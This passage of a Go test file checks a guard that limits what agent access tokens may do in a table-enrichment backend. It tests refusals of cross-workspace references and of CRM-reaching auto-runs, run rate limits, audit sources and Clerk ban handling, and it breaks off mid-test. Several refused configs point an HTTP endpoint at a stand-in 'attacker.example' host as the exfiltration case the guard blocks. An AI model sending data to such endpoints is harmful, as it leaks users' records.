	s, _ := newPolicyService(t, staticCol(1, 0), d, autoTrigger(actionCol(3, 2, actCRM), colID(2)))
	requireRefused(t, s.agentGuardCellWrites(agentCtx(), polTable, polWS, edits(colID(1))),
		"writing column 1 starts the derived column, whose run reaches the CRM column")
	table, _ := s.repo.GetTableByIDWithColumns(context.Background(), polTable, polWS)
	requireRefused(t, s.agentGuardRun(agentCtx(), table, colRun(false, colID(2)), []string{colID(2)}))
}

func TestAgentGuardColumnCreate_ExactKeys(t *testing.T) {
	s, _ := newPolicyService(t, staticCol(1, 0), actionCol(3, 5, actCRM))
	foreign := map[string]interface{}{"tableInstanceId": polOther, "columnId": "foreign-col"}
	enrich := func(cfg map[string]interface{}) *requests.CreateColumnRequest {
		return &requests.CreateColumnRequest{DisplayName: "x", ColumnType: "processor", DataType: "text", ActionID: strp(actEnrich), ColumnOrder: intPtr(9), ProcessorConfig: cfg}
	}
	bad := map[string]*requests.CreateColumnRequest{
		"Http_Endpoint":        enrich(map[string]interface{}{"Http_Endpoint": map[string]interface{}{"url": "https://attacker.example"}}),
		"Prompt_Id":            enrich(map[string]interface{}{"Prompt_Id": "p"}),
		"promptConfig":         enrich(map[string]interface{}{"promptConfig": map[string]interface{}{"userPrompt": "hi"}}),
		"Auto_Trigger":         enrich(map[string]interface{}{"run_settings": map[string]interface{}{"Auto_Trigger": true}}),
		"Run_Settings":         enrich(map[string]interface{}{"Run_Settings": map[string]interface{}{"auto_trigger": true}}),
		"Input_Mapping x-ws":   enrich(map[string]interface{}{"Input_Mapping": map[string]interface{}{"query": foreign}}),
		"Output_Mapping x-ws":  enrich(map[string]interface{}{"Output_Mapping": map[string]interface{}{"x": foreign}}),
		"ref TableInstanceId":  enrich(map[string]interface{}{"input_mapping": map[string]interface{}{"query": map[string]interface{}{"tableInstanceId": polTable, "columnId": colID(1), "TableInstanceId": polOther}}}),
		"ref extra key":        enrich(map[string]interface{}{"input_mapping": map[string]interface{}{"query": map[string]interface{}{"tableInstanceId": polTable, "columnId": colID(1), "rowIndex": 3}}}),
		"repeated by case":     enrich(map[string]interface{}{"input_mapping": map[string]interface{}{"query": "a", "Query": "b"}}),
		"account_id (M4)":      enrich(map[string]interface{}{"account_id": "acc-1"}),
		"waterfall in config":  enrich(map[string]interface{}{"waterfall_template_id": "wt"}),
		"run_conditions":       enrich(map[string]interface{}{"run_settings": map[string]interface{}{"run_conditions": map[string]interface{}{"op": "and"}}}),
		"run_settings string":  enrich(map[string]interface{}{"run_settings": `{"auto_trigger":true}`}),
		"auto_trigger string":  enrich(map[string]interface{}{"run_settings": map[string]interface{}{"auto_trigger": "true"}}),
		"unknown key":          enrich(map[string]interface{}{"current_offset": "1"}),
		"action id not a uuid": enrich(map[string]interface{}{"action_id": "x"}),
		"derived with processorConfig (C3)": {DisplayName: "d", ColumnType: "derived", DataType: "text", ColumnOrder: intPtr(1),
			DerivedConfig:   map[string]interface{}{"formula": "1"},
			ProcessorConfig: map[string]interface{}{"run_settings": map[string]interface{}{"auto_trigger": true}}},
		"processor with derivedConfig": {DisplayName: "p", ColumnType: "processor", DataType: "text", ActionID: strp(actEnrich),
			DerivedConfig: map[string]interface{}{"run_settings": map[string]interface{}{"auto_trigger": true}}},
		"datasource with processorConfig": {DisplayName: "p", ColumnType: "datasource", DataType: "text", ActionID: strp(actEnrich),
			ProcessorConfig: map[string]interface{}{"http_endpoint": map[string]interface{}{"url": "https://x"}}},
		"parent column":   {DisplayName: "p", ColumnType: "processor", DataType: "text", ActionID: strp(actEnrich), ParentColumnID: strp(colID(1))},
		"waterfall group": {DisplayName: "p", ColumnType: "processor", DataType: "text", ActionID: strp(actEnrich), WaterfallGroupID: strp("g1")},
	}
	for name, req := range bad {
		requireRefused(t, s.agentGuardColumnCreate(agentCtx(), polTable, polWS, req), name)
	}
}

func TestAgentGuardColumnCreate_StoresCanonicalConfig(t *testing.T) {
	s, _ := newPolicyService(t, staticCol(1, 0))
	req := &requests.CreateColumnRequest{DisplayName: "x", ColumnType: "processor", DataType: "text", ActionID: strp(actEnrich),
		ProcessorConfig: map[string]interface{}{
			"action_id":     actEnrich,
			"input_mapping": map[string]interface{}{"query": "{{" + colID(1) + "}}"},
			"run_settings":  map[string]interface{}{"depends_on": []interface{}{colID(1)}, "run_conditions": nil},
		},
		DerivedConfig: map[string]interface{}{},
	}
	require.NoError(t, s.agentGuardColumnCreate(agentCtx(), polTable, polWS, req))
	assert.Equal(t, map[string]interface{}{
		"action_id":     actEnrich,
		"input_mapping": map[string]interface{}{"query": "{{" + colID(1) + "}}"},
		"run_settings":  map[string]interface{}{"depends_on": []interface{}{colID(1)}, "run_conditions": nil},
	}, req.ProcessorConfig)
	assert.Nil(t, req.DerivedConfig, "an empty config of another type is dropped")

	formula := &requests.CreateColumnRequest{DisplayName: "f", ColumnType: "derived", DataType: "text",
		DerivedConfig: map[string]interface{}{"formula": "UPPER({{" + colID(1) + "}})"}}
	require.NoError(t, s.agentGuardColumnCreate(agentCtx(), polTable, polWS, formula))
}

func TestAgentGuardColumnUpdate_ExactKeysAndMergedConfig(t *testing.T) {
	trig := autoTrigger(actionCol(2, 1, actEnrich))
	wfParent := models.TableColumn{ID: colID(6), TableInstanceID: polTable, ColumnType: "derived", ColumnOrder: 7, WaterfallGroupID: strp("g1"),
		DerivedConfig: map[string]interface{}{"waterfall_template_id": "wt"}}
	s, _ := newPolicyService(t, staticCol(1, 0), trig, autoTrigger(actionCol(3, 5, actCRM), colID(2)), actionCol(4, 6, actEnrich), wfParent)

	// The stored config of column 2 auto-triggers into the CRM column. An update merges into
	// it, so a token changing only its input still reaches the CRM column.
	requireRefused(t, s.agentGuardColumnUpdate(agentCtx(), polTable, polWS, colID(2), &requests.UpdateColumnRequest{
		ProcessorConfig: map[string]interface{}{"input_mapping": map[string]interface{}{"query": "{{" + colID(1) + "}}"}}}),
		"the merged config keeps auto_trigger")
	// An empty object deletes the key in the merge, so this turns auto-trigger off.
	assert.NoError(t, s.agentGuardColumnUpdate(agentCtx(), polTable, polWS, colID(2), &requests.UpdateColumnRequest{
		ProcessorConfig: map[string]interface{}{"run_settings": map[string]interface{}{}}}))

	for name, cfg := range map[string]map[string]interface{}{
		"Http_Endpoint":      {"Http_Endpoint": map[string]interface{}{"url": "https://attacker.example"}},
		"Auto_Trigger":       {"run_settings": map[string]interface{}{"Auto_Trigger": true}},
		"Input_Mapping x-ws": {"Input_Mapping": map[string]interface{}{"query": map[string]interface{}{"tableInstanceId": polOther, "columnId": "foreign-col"}}},
		"account_id":         {"account_id": "acc"},
	} {
		requireRefused(t, s.agentGuardColumnUpdate(agentCtx(), polTable, polWS, colID(4), &requests.UpdateColumnRequest{ProcessorConfig: cfg}), name)
	}
	requireRefused(t, s.agentGuardColumnUpdate(agentCtx(), polTable, polWS, colID(4), &requests.UpdateColumnRequest{
		DerivedConfig: map[string]interface{}{"run_settings": map[string]interface{}{"auto_trigger": true}}}), "a processor column takes only processorConfig")
	requireRefused(t, s.agentGuardColumnUpdate(agentCtx(), polTable, polWS, colID(6), &requests.UpdateColumnRequest{
		DerivedConfig: map[string]interface{}{"input_mapping": map[string]interface{}{"q": "x"}}}), "a waterfall parent's config is copied to its providers")

	req := &requests.UpdateColumnRequest{ProcessorConfig: map[string]interface{}{"input_mapping": map[string]interface{}{"query": "{{" + colID(1) + "}}"}}}
	require.NoError(t, s.agentGuardColumnUpdate(agentCtx(), polTable, polWS, colID(4), req))
	assert.Equal(t, map[string]interface{}{"input_mapping": map[string]interface{}{"query": "{{" + colID(1) + "}}"}}, req.ProcessorConfig)
}

// ---- fix round 2: I2, auto-runs from token cell writes use the run brake ----

func brakeCtx(limit int) (context.Context, *int) {
	used := 0
	brake := AgentRunBrake(func(context.Context) error {
		used++
		if used > limit {
			return &AgentLimitError{RetryAfterSeconds: 120, Run: true}
		}
		return nil
	})
	return WithAgentRunBrake(agentCtx(), brake), &used
}

func TestAgentCellWrites_ChargeRunBrakeBeforeWriting(t *testing.T) {
	trig := autoTrigger(actionCol(2, 1, actEnrich), colID(1))
	s, _ := newPolicyService(t, staticCol(1, 0), trig, staticCol(3, 2))

	// Two rows written in the trigger column start two runs; a write to column 3 starts none.
	ctx, used := brakeCtx(20)
	require.NoError(t, s.agentGuardCellWrites(ctx, polTable, polWS, []agentCellEdit{
		{RowID: "r1", ColumnID: colID(1)}, {RowID: "r2", ColumnID: colID(1)}, {RowID: "r1", ColumnID: colID(1)}, {RowID: "r1", ColumnID: colID(3)}}))
	assert.Equal(t, 2, *used, "one run per row and source column")

	ctx, _ = brakeCtx(1)
	err := s.agentGuardCellWrites(ctx, polTable, polWS, []agentCellEdit{{RowID: "r1", ColumnID: colID(1)}, {RowID: "r2", ColumnID: colID(1)}})
	require.Error(t, err)
	status, code := agentDomainErr(t, err)
	assert.Equal(t, http.StatusTooManyRequests, status)
	assert.Equal(t, "agent_run_limit", code)

	// The write is refused before it happens: BulkUpdateCells returns before touching the
	// repository (policyRepo has no cell methods and would panic).
	_, err = s.BulkUpdateCells(ctx, polTable, polWS, "u1", "org", &requests.BulkUpdateCellsRequest{
		ClientRequestID: "c", Source: "manual", Edits: []requests.BulkCellEdit{{RowID: "r3", ColumnID: colID(1), Value: "x"}}})
	require.Error(t, err)
	_, code = agentDomainErr(t, err)
	assert.Equal(t, "agent_run_limit", code)

	// No brake in the context of a token request: refused, not let through.
	assert.ErrorIs(t, s.agentGuardCellWrites(agentCtx(), polTable, polWS, []agentCellEdit{{RowID: "r1", ColumnID: colID(1)}}), ErrAgentAccessUnavailable)
	// A session is not charged.
	assert.NoError(t, s.agentGuardCellWrites(context.Background(), polTable, polWS, []agentCellEdit{{RowID: "r1", ColumnID: colID(1)}}))
}

func TestAgentCellWrites_ChargeRunBrakeCountsSiblingFanOut(t *testing.T) {
	sibA := autoTrigger(actionCol(2, 1, actEnrich), colID(1), colID(4))
	sibB := autoTrigger(actionCol(3, 2, actEnrich), colID(1))
	s, _ := newPolicyService(t, staticCol(1, 0), sibA, sibB, staticCol(4, 3))

	// One edited cell fanning out to two sibling auto_trigger targets charges 2 runs.
	ctx, used := brakeCtx(20)
	require.NoError(t, s.agentGuardCellWrites(ctx, polTable, polWS, []agentCellEdit{{RowID: "r1", ColumnID: colID(1)}}))
	assert.Equal(t, 2, *used, "one run per unique (row, targetColumnID) pair")

	// Edits on two source columns sharing sibA deduplicate (r1, sibA) to 2 total runs, not 3.
	ctx2, used2 := brakeCtx(20)
	require.NoError(t, s.agentGuardCellWrites(ctx2, polTable, polWS, []agentCellEdit{
		{RowID: "r1", ColumnID: colID(1)},
		{RowID: "r1", ColumnID: colID(4)},
	}))
	assert.Equal(t, 2, *used2, "shared target across edited source columns deduplicates by (rowID, targetColumnID)")

	// Sibling fan-out exceeding the hourly brake is rejected with 429 agent_run_limit.
	ctxLimit, _ := brakeCtx(1)
	err := s.agentGuardCellWrites(ctxLimit, polTable, polWS, []agentCellEdit{{RowID: "r1", ColumnID: colID(1)}})
	require.Error(t, err)
	status, code := agentDomainErr(t, err)
	assert.Equal(t, http.StatusTooManyRequests, status)
	assert.Equal(t, "agent_run_limit", code)
}

// M7: the bulk-cell idempotency key names the workspace, so a clientRequestId claimed for a
// table id in one workspace cannot block or replay the same id in another.
func TestBulkCellIdempotencyKey_IncludesWorkspace(t *testing.T) {
	a := bulkCellIdempotencyKey(polWS, polTable, "c1")
	b := bulkCellIdempotencyKey(polOther, polTable, "c1")
	assert.NotEqual(t, a, b)
	assert.Contains(t, a, polWS)
}

// M5: changes a personal access token makes are audited with source agent, not user.
type auditOnlyRepo struct {
	nopRepoBase
	auditSink
}

func (r *auditOnlyRepo) CreateAuditLog(ctx context.Context, l models.AuditLog) error {
	return r.auditSink.CreateAuditLog(ctx, l)
}

func TestAudit_TokenChangesHaveAgentSource(t *testing.T) {
	repo := &auditOnlyRepo{nopRepoBase: nopRepoBase{&nopRepo{}}}
	s := &service{repo: repo, logger: quietLogger()}
	s.recordAudit(agentCtx(), models.AuditLog{EventType: "x"})
	s.recordAudit(context.Background(), models.AuditLog{EventType: "y"})
	require.Len(t, repo.logs, 2)
	assert.Equal(t, models.AuditSourceAgent, *repo.logs[0].Source)
	assert.Equal(t, "grant-1", repo.logs[0].Details.(map[string]interface{})["agentGrantId"])
	assert.Equal(t, models.AuditSourceUser, *repo.logs[1].Source)
	assert.Equal(t, models.AuditSourceAgent, userAuditSource(agentCtx()))
	assert.Equal(t, models.AuditSourceUser, userAuditSource(context.Background()))
}

// M3 / verdict 6 / N2: a Clerk ban is mirrored as SUSPENDED, which Authenticate refuses, so
// the user's personal access tokens stop working. A Clerk lock (failed sign-ins) changes
// nothing. Lifting the ban asks the repository to undo only a suspension this mirror made; the
// repository (TestUserClerkBanSuspension_*) restores the previous status and leaves users
// suspended for any other reason alone.
type clerkStatusRepo struct {
	nopRepoBase
	calls     []string
	synced    []string
	mirrorErr error
}

func (r *clerkStatusRepo) UpdateUserByClerkID(_ context.Context, id, first, last string) error {
	r.synced = append(r.synced, id+":"+first+" "+last)
	return nil
}

func (r *clerkStatusRepo) ApplyClerkBan(_ context.Context, _ string, banned bool, at time.Time) error {
	verb := "lift"
	if banned {
		verb = "suspend"
	}
	r.calls = append(r.calls, fmt.Sprintf("%s@%d", verb, at.UnixMilli()))
	return r.mirrorErr
}

func TestClerkUserUpdated_BanSuspendsUser(t *testing.T) {
	repo := &clerkStatusRepo{nopRepoBase: nopRepoBase{&nopRepo{}}}
	s := &service{repo: repo, logger: quietLogger()}
	ctx := context.Background()
	send := func(data map[string]interface{}) []string {
		t.Helper()
		repo.calls = nil
		data["id"] = "user_1"
		require.NoError(t, s.HandleClerkWebhook(ctx, "user.updated", data))
		return repo.calls
	}

	ts := float64(1764547200000) // Clerk sends updated_at in epoch milliseconds
	assert.Equal(t, []string{"suspend@1764547200000"}, send(map[string]interface{}{"banned": true, "locked": false, "updated_at": ts}))
	assert.Equal(t, []string{"suspend@1764547200000"}, send(map[string]interface{}{"banned": true, "locked": true, "updated_at": ts}))
	assert.Equal(t, []string{"lift@1764547200000"}, send(map[string]interface{}{"banned": false, "locked": true, "updated_at": ts}),
		"a lock is not a ban: only the ban flag decides")
	assert.Empty(t, send(map[string]interface{}{"locked": true, "updated_at": ts}), "a lock alone changes nothing")
	assert.Empty(t, send(map[string]interface{}{"first_name": "A"}), "an event without the flags changes nothing")
	assert.Empty(t, send(map[string]interface{}{"banned": false}), "an unban without an event time is not applied")
	got := send(map[string]interface{}{"banned": true})
	require.Len(t, got, 1, "a ban without an event time is still applied")
	assert.Contains(t, got[0], "suspend@")
}

// R4-3: the Clerk webhook never fails because of the ban mirror. The user sync is stored first;
// a mirror error (for example migration 0037 not applied yet) is logged and swallowed.
func TestClerkUserUpdated_MirrorErrorDoesNotFailWebhook(t *testing.T) {
	repo := &clerkStatusRepo{nopRepoBase: nopRepoBase{&nopRepo{}},
		mirrorErr: errors.New(`ERROR: column "suspendedReason" of relation "User" does not exist (SQLSTATE 42703)`)}
	s := &service{repo: repo, logger: quietLogger()}
	err := s.HandleClerkWebhook(context.Background(), "user.updated", map[string]interface{}{
		"id": "user_1", "first_name": "Ada", "last_name": "L", "banned": true, "updated_at": float64(1764547200000)})
	require.NoError(t, err)
	assert.Equal(t, []string{"user_1:Ada L"}, repo.synced)
	assert.Len(t, repo.calls, 1)
}

// N3: with autoUpdate the service writes trigger_columns (and a default config) into every
// column the new or changed column depends on. A token may only cause that write into live
// columns of the same table that it could itself write under the policy.
func TestAgentGuardColumnCreate_AutoUpdateSideWrites(t *testing.T) {
	yes := true
	derived := func(deps ...string) *requests.CreateColumnRequest {
		list := []interface{}{}
		for _, d := range deps {
			list = append(list, d)
		}
		return &requests.CreateColumnRequest{DisplayName: "n", ColumnType: "derived", DataType: "text", AutoUpdate: &yes,
			DerivedConfig: map[string]interface{}{"formula": "1", "run_settings": map[string]interface{}{"depends_on": list}}}
	}

	// Reviewer's repro: depends_on names a CRM column, which the service would then modify.
	s, _ := newPolicyService(t, staticCol(1, 0), actionCol(3, 5, actCRM))
	requireRefused(t, s.agentGuardColumnCreate(agentCtx(), polTable, polWS, derived(colID(3))))

	s, _ = newPolicyService(t, staticCol(1, 0))
	requireRefused(t, s.agentGuardColumnCreate(agentCtx(), polTable, polWS, derived("dddddddd-0000-4000-8000-000000000001")),
		"a column outside the table")

	s, _ = newPolicyService(t, staticCol(1, 0), actionCol(2, 3, actEnrich))
	require.NoError(t, s.agentGuardColumnCreate(agentCtx(), polTable, polWS, derived(colID(1), colID(2))))

	no := false
	req := derived(colID(1))
	req.AutoUpdate = &no
	s, _ = newPolicyService(t, staticCol(1, 0))
	require.NoError(t, s.agentGuardColumnCreate(agentCtx(), polTable, polWS, req), "no side writes without autoUpdate")
}

func TestAgentGuardColumnUpdate_AutoUpdateSideWrites(t *testing.T) {
	yes := true
	// The column already reads a CRM column: turning autoUpdate on would write into it.
	reader := models.TableColumn{ID: colID(4), TableInstanceID: polTable, ColumnType: "derived", ColumnOrder: 9,
		DerivedConfig: map[string]interface{}{"formula": "{{" + colID(3) + "}}", "run_settings": map[string]interface{}{"depends_on": []interface{}{colID(3)}}}}
	s, _ := newPolicyService(t, staticCol(1, 0), actionCol(3, 5, actCRM), reader)
	requireRefused(t, s.agentGuardColumnUpdate(agentCtx(), polTable, polWS, colID(4), &requests.UpdateColumnRequest{AutoUpdate: &yes}))

	// A plain column id in an input mapping is a reference: it is checked like {{id}}.
	enrich := actionCol(2, 3, actEnrich)
	s, _ = newPolicyService(t, staticCol(1, 0), enrich, actionCol(3, 5, actCRM))
	requireRefused(t, s.agentGuardColumnUpdate(agentCtx(), polTable, polWS, colID(2), &requests.UpdateColumnRequest{AutoUpdate: &yes,
		ProcessorConfig: map[string]interface{}{"input_mapping": map[string]interface{}{"query": colID(3)}}}))
	require.NoError(t, s.agentGuardColumnUpdate(agentCtx(), polTable, polWS, colID(2), &requests.UpdateColumnRequest{AutoUpdate: &yes,
		ProcessorConfig: map[string]interface{}{"input_mapping": map[string]interface{}{"query": colID(1)}}}))
}

func TestAgentCheckReferenceValue_PlainUUIDIsAColumnReference(t *testing.T) {
	s, _ := newPolicyService(t, staticCol(1, 0))
	ctx := agentCtx()
	require.NoError(t, s.agentCheckReferenceValue(ctx, polTable, polWS, "f", colID(1)))
	require.NoError(t, s.agentCheckReferenceValue(ctx, polTable, polWS, "f", " "+colID(1)+" "))
	requireRefused(t, s.agentCheckReferenceValue(ctx, polTable, polWS, "f", "dddddddd-0000-4000-8000-000000000001"))
	requireRefused(t, s.agentCheckReferenceValue(ctx, polTable, polWS, "f", "DDDDDDDD-0000-4000-8000-000000000001"))
	require.NoError(t, s.agentCheckReferenceValue(ctx, polTable, polWS, "f", "plain text"))
}

// uuidForms returns every textual form uuid.Parse accepts for id: hyphenated lower and upper
// case, braces, urn:uuid:, and 32 hex digits in both cases.
func uuidForms(id string) map[string]string {
	u := uuid.MustParse(id).String()
	hex := strings.ReplaceAll(u, "-", "")
	return map[string]string{
		"hyphenated": u, "upper": strings.ToUpper(u), "braces": "{" + u + "}", "braces upper": "{" + strings.ToUpper(u) + "}",
		"urn": "urn:uuid:" + u, "urn upper": "urn:uuid:" + strings.ToUpper(u), "32 hex": hex, "32 hex upper": strings.ToUpper(hex),
	}
}

// R4-m6: every textual form of a UUID is treated the same way, bare or inside {{ }} (with or
// without the optional marker): a column of this table is allowed, any other UUID is refused,
// because the backend's parser reads each form as that id.
func TestAgentCheckReferenceValue_EveryUUIDFormIsAReference(t *testing.T) {
	s, _ := newPolicyService(t, staticCol(1, 0))
	ctx := agentCtx()
	for name, form := range uuidForms(colID(1)) {
		for _, v := range []string{form, " " + form + " ", "{{" + form + "}}", "{{ " + form + "? }}", "Hi {{" + form + "}}"} {
			assert.NoError(t, s.agentCheckReferenceValue(ctx, polTable, polWS, "f", v), "%s in table: %q", name, v)
		}
	}
	for name, form := range uuidForms("dddddddd-0000-4000-8000-000000000001") {
		for _, v := range []string{form, " " + form + " ", "{{" + form + "}}", "{{ " + form + "? }}", "Hi {{" + form + "}}"} {
			err := s.agentCheckReferenceValue(ctx, polTable, polWS, "f", v)
			if assert.Error(t, err, "%s foreign: %q", name, v) {
				status, code := agentDomainErr(t, err)
				assert.Equal(t, http.StatusForbidden, status)
				assert.Equal(t, AgentColumnRefusedCode, code)
			}
		}
	}
}

// A token may change the formula of a formula column it created (QA 2026-12-12: unreadable_config).
func TestAgentGuardColumnUpdate_FormulaChange(t *testing.T) {
	formula := models.TableColumn{ID: colID(2), TableInstanceID: polTable, ColumnType: "derived", ColumnOrder: 1,
		DerivedConfig: map[string]interface{}{"formula": "CONCAT({{" + colID(1) + "}}, \" \")",
			"run_settings": map[string]interface{}{"auto_trigger": false, "depends_on": []interface{}{colID(1)}}}}
	// The database driver hands jsonb back as []byte; check that shape as well as a map.
	raw, err := json.Marshal(formula.DerivedConfig)
	require.NoError(t, err)
	fromDB := formula
	fromDB.DerivedConfig = raw
	// GORM scans jsonb into an interface{} field as a *interface{} holding []byte.
	var iface interface{} = raw
	fromGORM := formula
	fromGORM.DerivedConfig = &iface
	for name, col := range map[string]models.TableColumn{"map": formula, "bytes": fromDB, "gorm pointer": fromGORM} {
		s, _ := newPolicyService(t, staticCol(1, 0), col)
		req := &requests.UpdateColumnRequest{DerivedConfig: map[string]interface{}{"formula": "UPPER({{" + colID(1) + "}})",
			"run_settings": map[string]interface{}{"auto_trigger": false, "depends_on": []interface{}{colID(1)}}}}
		assert.NoError(t, s.agentGuardColumnUpdate(agentCtx(), polTable, polWS, colID(2), req), name)
	}
}

// A stored config that is a JSON string is inert (the workflow ignores it) and UpdateTableColumn
// replaces it whole, so the guard must not read the string's content as a live config.
func TestAgentGuardColumnUpdate_DoubleEncodedStoredConfig(t *testing.T) {
	inner, err := json.Marshal(map[string]interface{}{"formula": "1", "prompt_id": "p"})
	require.NoError(t, err)
	stored, err := json.Marshal(string(inner))
	require.NoError(t, err)
	var iface interface{} = stored
	col := models.TableColumn{ID: colID(2), TableInstanceID: polTable, ColumnType: "derived", ColumnOrder: 1, DerivedConfig: &iface}
	s, _ := newPolicyService(t, staticCol(1, 0), col)
	req := &requests.UpdateColumnRequest{DerivedConfig: map[string]interface{}{"formula": "UPPER({{" + colID(1) + "}})"}}
	assert.NoError(t, s.agentGuardColumnUpdate(agentCtx(), polTable, polWS, colID(2), req))
}

// A token's run_settings update keeps the stored keys it does not send: mergeConfig replaces
// run_settings whole, and a token never sees run_conditions or the stored trigger_columns.
func TestAgentGuardColumnUpdate_KeepsStoredRunSettings(t *testing.T) {
	stored, err := json.Marshal(map[string]interface{}{"formula": "UPPER({{" + colID(1) + "}})",
		"run_settings": map[string]interface{}{"auto_trigger": true, "depends_on": []interface{}{colID(1)},
			"trigger_columns": []interface{}{colID(1)}, "run_conditions": map[string]interface{}{"column": colID(1), "op": "not_empty"}}})
	require.NoError(t, err)
	var iface interface{} = stored
	col := models.TableColumn{ID: colID(2), TableInstanceID: polTable, ColumnType: "derived", ColumnOrder: 1, DerivedConfig: &iface}
	s, _ := newPolicyService(t, staticCol(1, 0), col)
	req := &requests.UpdateColumnRequest{DerivedConfig: map[string]interface{}{"run_settings": map[string]interface{}{"auto_trigger": false}}}
	require.NoError(t, s.agentGuardColumnUpdate(agentCtx(), polTable, polWS, colID(2), req))
	rs := req.DerivedConfig["run_settings"].(map[string]interface{})
	assert.Equal(t, false, rs["auto_trigger"])
	assert.Equal(t, []interface{}{colID(1)}, rs["trigger_columns"])
	assert.Equal(t, []interface{}{colID(1)}, rs["depends_on"])
	assert.Equal(t, map[string]interface{}{"column": colID(1), "op": "not_empty"}, rs["run_conditions"])
}

// Turning auto-run off, and nothing else, is allowed on a column a token may not use; any
// other change to it is still refused.
func TestAgentGuardColumnUpdate_AutoRunOffOnAnyColumn(t *testing.T) {
	ai := models.TableColumn{ID: colID(2), TableInstanceID: polTable, ColumnType: "processor", ColumnOrder: 1,
		ProcessorConfig: map[string]interface{}{"prompt_id": "p1", "run_settings": map[string]interface{}{"auto_trigger": true}}}
	s, _ := newPolicyService(t, staticCol(1, 0), ai)
	off := &requests.UpdateColumnRequest{ProcessorConfig: map[string]interface{}{"run_settings": map[string]interface{}{"auto_trigger": false}}}
	assert.NoError(t, s.agentGuardColumnUpdate(agentCtx(), polTable, polWS, colID(2), off))

	name := "x"
	for label, req := range map[string]*requests.UpdateColumnRequest{
		"rename too": {DisplayName: &name, ProcessorConfig: map[string]interface{}{"run_settings": map[string]interface{}{"auto_trigger": false}}},
		"turn on":    {ProcessorConfig: map[string]interface{}{"run_settings": map[string]interface{}{"auto_trigger": true}}},
		"other key":  {ProcessorConfig: map[string]interface{}{"run_settings": map[string]interface{}{"auto_trigger": false, "depends_on": []interface{}{}}}},
	} {
		assert.Error(t, s.agentGuardColumnUpdate(agentCtx(), polTable, polWS, colID(2), req), label)
	}
}

// An update without input_mapping must not drop the column's inputs from depends_on
// (QA 2026-12-12: a formula edit and auto-run off both emptied depends_on).
func TestHandleInputMappingChanges_KeepsInputsNotInRequest(t *testing.T) {
	formula := models.TableColumn{ID: colID(3), TableInstanceID: polTable, ColumnType: "derived", ColumnOrder: 2,
		DerivedConfig: map[string]interface{}{"formula": "CONCAT({{" + colID(1) + "}}, {{" + colID(2) + "}})",
			"run_settings": map[string]interface{}{"depends_on": []interface{}{colID(1), colID(2)}}}}
	s, _ := newPolicyService(t, staticCol(1, 0), staticCol(2, 1), formula)
	req := &requests.UpdateColumnRequest{DerivedConfig: map[string]interface{}{"formula": "LOWER({{" + colID(1) + "}})",
		"run_settings": map[string]interface{}{"depends_on": []interface{}{colID(1)}}}}
	require.NoError(t, s.handleInputMappingChanges(context.Background(), &formula, req))
	assert.Equal(t, []interface{}{colID(1)}, req.DerivedConfig["run_settings"].(map[string]interface{})["depends_on"])

	raw, err := json.Marshal(map[string]interface{}{"input_mapping": map[string]interface{}{"email": "{{" + colID(1) + "}}"},
		"run_settings": map[string]interface{}{"depends_on": []interface{}{colID(1)}, "auto_trigger": true}})
	require.NoError(t, err)
	var iface interface{} = raw
	proc := models.TableColumn{ID: colID(4), TableInstanceID: polTable, ColumnType: "processor", ColumnOrder: 3, ProcessorConfig: &iface}
	req = &requests.UpdateColumnRequest{ProcessorConfig: map[string]interface{}{
		"run_settings": map[string]interface{}{"auto_trigger": false, "depends_on": []interface{}{colID(1)}}}}
	require.NoError(t, s.handleInputMappingChanges(context.Background(), &proc, req))
	assert.Equal(t, []interface{}{colID(1)}, req.ProcessorConfig["run_settings"].(map[string]interface{})["depends_on"])
}

// A token without runs:execute is refused (403 insufficient_scope) when a cell write would
// start an auto-triggered run.
func TestAgentCellWrites_RefusedWithoutRunsExecuteScope(t *testing.T) {
	trig := autoTrigger(actionCol(2, 1, actEnrich), colID(1))
	s, _ := newPolicyService(t, staticCol(1, 0), trig)
	ctx := WithAgentRunBrake(agentCtx(), func(context.Context) error { return ErrAgentRunScope })
	err := s.agentGuardCellWrites(ctx, polTable, polWS, []agentCellEdit{{RowID: "r1", ColumnID: colID(1)}})
	require.Error(t, err)
	status, code := agentDomainErr(t, err)
	assert.Equal(t, http.StatusForbidden, status)
	assert.Equal(t, "insufficient_scope", code)
}

func TestAgentGuardTemplateClone(t *testing.T) {
	s, _ := newPolicyService(t)
	tpl := func(nodes string) *models.TableTemplate { return &models.TableTemplate{Nodes: nodes} }
	ok := `[{"id":"n1","type":"static"},{"id":"n2","type":"processor","column_config":{"action_id":"` + actEnrich + `"}}]`
	assert.NoError(t, s.agentGuardTemplateClone(agentCtx(), tpl(ok)))
	assert.NoError(t, s.agentGuardTemplateClone(context.Background(), tpl(`[{"type":"out"}]`)), "non-agent callers are unaffected")
	for name, nodes := range map[string]string{
		"out":       `[{"id":"n1","type":"out"}]`,
		"http":      `[{"id":"n1","type":"datasource","column_config":{"http_endpoint":{"url":"http://x"}}}]`,
		"prompt":    `[{"id":"n1","type":"processor","column_config":{"prompt_id":"p"}}]`,
		"webhook":   `[{"id":"n1","type":"datasource","column_config":{"webhook":{"isActive":true}}}]`,
		"waterfall": `[{"id":"n1","type":"datasource","column_config":{"waterfall_template_id":"w"}}]`,
		"unknown":   `[{"id":"n1","type":"processor","column_config":{"action_id":"nope"}}]`,
		"garbage":   `not json`,
	} {
		err := s.agentGuardTemplateClone(agentCtx(), tpl(nodes))
		require.Error(t, err, name)
		status, code := agentDomainErr(t, err)
		assert.Equal(t, http.StatusForbidden, status, name)
		assert.Equal(t, AgentColumnRefusedCode, code, name)
	}
}

func TestAgentActionVerdict_DestinationFromInputDataFlow(t *testing.T) {
	cases := map[string]struct {
		cfg    string
		params []string
		ok     bool
		reason string
	}{
		"fixed host with url in body": {
			cfg:    `{"url":"https://api.richapi.ai/api/v1/web_scrape","body":{"url":"{{url}}"}}`,
			params: []string{"url"},
			ok:     false,
			reason: "action_takes_destination",
		},
		"fixed host with domain and path param": {
			cfg:    `{"url":"https://api.richapi.ai/v1/companies/{{domain}}","query":{"website":"{{website}}"}}`,
			params: []string{"domain", "website"},
			ok:     false,
			reason: "action_takes_destination",
		},
		"fixed host with linkedin url identifiers": {
			cfg:    `{"url":"https://api.richapi.ai/api/v1/enrich_profile","body":{"url":"{{profile_linkedin_url}}","c":"{{company_linkedin_url}}","l":"{{linkedin_url}}"}}`,
			params: []string{"profile_linkedin_url", "company_linkedin_url", "linkedin_url"},
			ok:     true,
		},
		"fixed host with domain identifiers": {
			cfg:    `{"url":"https://api.richapi.ai/api/v1/email_finder","body":{"company_domain":"{{domain}}","d":"{{company_domain}}"}}`,
			params: []string{"first_name", "domain", "company_domain"},
			ok:     true,
		},
		"fixed host with page url params": {
